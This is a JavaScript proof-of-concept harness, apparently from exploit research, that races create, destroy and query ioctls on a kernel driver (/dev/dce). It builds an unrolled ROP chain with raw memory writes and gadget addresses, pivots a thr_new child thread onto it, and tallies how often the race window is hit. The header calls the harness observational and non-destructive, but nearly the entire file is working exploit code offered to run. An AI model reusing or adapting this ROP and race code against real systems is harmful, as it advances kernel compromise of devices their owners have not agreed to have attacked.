// Finding 6 — dce create/destroy race, OBSERVATIONAL harness (v1).
//
// Non-destructive by construction: a single id (0x10) is raced, so at most one
// live EOP exists and dce_alloc_eop never exhausts its 32-slot pool -> the race
// stays in the benign region (a) (lost write into still-free memory); the panic
// (b) and double-free (c) paths require pool exhaustion, which we never cause,
// and no reclaim object is sprayed. We only MEASURE the window.
//
// Mechanism: main opens /dev/dce, spawns a thr_new child that runs an unrolled
// destroy-spam ROP chain, then main itself runs an interleaved create/query loop
// concurrently. The child's ioctl fd (runtime) is injected into its ROP via the
// open call's store_abs forwarding (rop.js). poc_main tallies main's create/query
// outcomes (the window-hit proxy = query 'gone' right after a fresh create) and
// confirms the child ran to completion.
//
// Swap over payload.js to run. Fallbacks: dce_shakedown.js (v0), payload.probes.js, payload.f12.js.

const SYS_OPEN = 0x5;
const SYS_IOCTL = 0x36;
// O_RDWR (=2) from core.js — do not redeclare.
const SYS_THR_NEW = 0x1c7;
const SYS_THR_EXIT = 0x1af;
const DCE_IOCTL = 0xc0588212;
const DCE_F = 0x1000; // id 0x10
const OP_CREATE = 0;
const OP_DESTROY = 1;
const OP_QUERY = 2;

const CHILD_DESTROYS = 16; // unrolled destroy ioctls in the child (own buffer, not ROP-budget bound)
const MAIN_ROUNDS = 12; // create+query pairs in the main loop; keeps the main ROP chain under ROP_LIMIT
// main ROP budget ~= 54 + 42*MAIN_ROUNDS + 3*CHILD_DESTROYS words (must stay < 768); 12/16 -> ~606
const CHILD_DONE = 0xd02e;

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

let race = null;

function mk_dce_arg(op) {
  const a = malloc(0x58);
  for (let i = 0; i < 0x58; i += 8) write64(a + i, 0);
  write32(a + 0x00, op);
  write32(a + 0x04, DCE_F);
  return a;
}

function poc_run() {
  const backing = native_context.stage.backing;
  const t = native_context.targets;

  const path = malloc(16);
  const nm = '/dev/dce';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  const create_arg = mk_dce_arg(OP_CREATE);
  const query_arg = mk_dce_arg(OP_QUERY);
  const destroy_arg = mk_dce_arg(OP_DESTROY);

  // ---- child destroy-spam ROP (unrolled) ----
  const child_rop = malloc(0x800);
  const child_stack = malloc(0x100);
  const child_tls = malloc(0x100);
  for (let i = 0; i < 0x100; i += 8) write64(child_tls + i, 0);
  const child_marker = malloc(8);
  write64(child_marker, 0);
  const thr_param = malloc(0x68);
  for (let i = 0; i < 0x68; i += 8) write64(thr_param + i, 0);

  const fd_slots = [];
  let p = child_rop;
  for (let k = 0; k < CHILD_DESTROYS; k++) {
    write64(p, t.pop_rax); p += 8; write64(p, SYS_IOCTL); p += 8;
    write64(p, t.pop_rdi); p += 8; fd_slots.push(p); write64(p, 0); p += 8; // fd (patched by store_abs)
    write64(p, t.pop_rsi); p += 8; write64(p, DCE_IOCTL); p += 8;
    write64(p, t.pop_rdx); p += 8; write64(p, destroy_arg); p += 8;
    write64(p, t.syscall_wrapper); p += 8;
  }
  // done-marker then thr_exit(0) for a clean child exit
  write64(p, t.pop_rdi); p += 8; write64(p, child_marker); p += 8;
  write64(p, t.pop_rax); p += 8; write64(p, CHILD_DONE); p += 8;
  write64(p, t.store_rax); p += 8;
  write64(p, t.pop_rax); p += 8; write64(p, SYS_THR_EXIT); p += 8;
  write64(p, t.pop_rdi); p += 8; write64(p, 0); p += 8;
  write64(p, t.syscall_wrapper); p += 8;

  // child entry: start_func=pop_rsp; tf_rsp = ((stack_base+stack_size)&~0xf)-8 = child_stack+0xe8
  write64(child_stack + 0xe8, child_rop);
  write64(thr_param + 0x00, t.pop_rsp);
  write64(thr_param + 0x10, child_stack);
  write64(thr_param + 0x18, 0xf0);
  write64(thr_param + 0x20, child_tls);
  write64(thr_param + 0x28, 0x100);

  race = { backing, marker_off: child_marker - backing, rounds: MAIN_ROUNDS, first_slot: 3 };

  // open("/dev/dce"): fd forwarded into main {fd:true} ioctls AND into the child
  // ROP fd slots via store_abs.
  const op = poc_syscall(SYS_OPEN, [path, O_RDWR, 0]);
  op.socket = true;
  op.store_abs = fd_slots;
  // spawn the destroy-spam child (its fd slots are already patched by open above).
  const spawn = poc_syscall(SYS_THR_NEW, [thr_param, 0x68]);

  // main create/query loop, concurrent with the child.
  const calls = [op, spawn];
  for (let k = 0; k < MAIN_ROUNDS; k++) {
    const cr = poc_syscall(SYS_IOCTL, [0, DCE_IOCTL, create_arg]);
    cr.fd = true;
    const q = poc_syscall(SYS_IOCTL, [0, DCE_IOCTL, query_arg]);
    q.fd = true;
    calls.push(cr, q);
  }
  // slots: 0 getpid, 1 open, 2 thr_new, 3 create0, 4 query0, 5 create1, 6 query1, ...
  return calls;
}

function poc_main() {
  if (!race) {
    beacon('DCE1', 'race missing');
    flush_beacons();
    return;
  }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const marker = stage_view.getUint32(race.marker_off, true) >>> 0;

  let fresh = 0; // create -> 0 (new EOP allocated this round)
  let dup = 0; // create -> -16 EBUSY (id still live)
  let cre_other = 0;
  let found = 0; // query -> 0
  let gone = 0; // query -> <0 (destroyed)
  let hits = 0; // window-hit proxy: fresh create immediately followed by a 'gone' query
  for (let k = 0; k < race.rounds; k++) {
    const cr = slot(race.first_slot + 2 * k);
    const q = slot(race.first_slot + 2 * k + 1);
    if (cr === 0) fresh++;
    else if (cr === -16) dup++;
    else cre_other++;
    if (q === 0) found++;
    else gone++;
    if (cr === 0 && q < 0) hits++;
  }
  beacon('DCE1', `child_done=${marker === CHILD_DONE ? 1 : 0}(0x${marker.toString(16)}) open=${slot(1)} thr_new=${slot(2)}`);
  flush_beacons();
  beacon(
    'DCE1',
    `rounds=${race.rounds} create[fresh=${fresh} dup=${dup} other=${cre_other}] query[found=${found} gone=${gone}] window_hits=${hits}`,
  );
  flush_beacons();
}
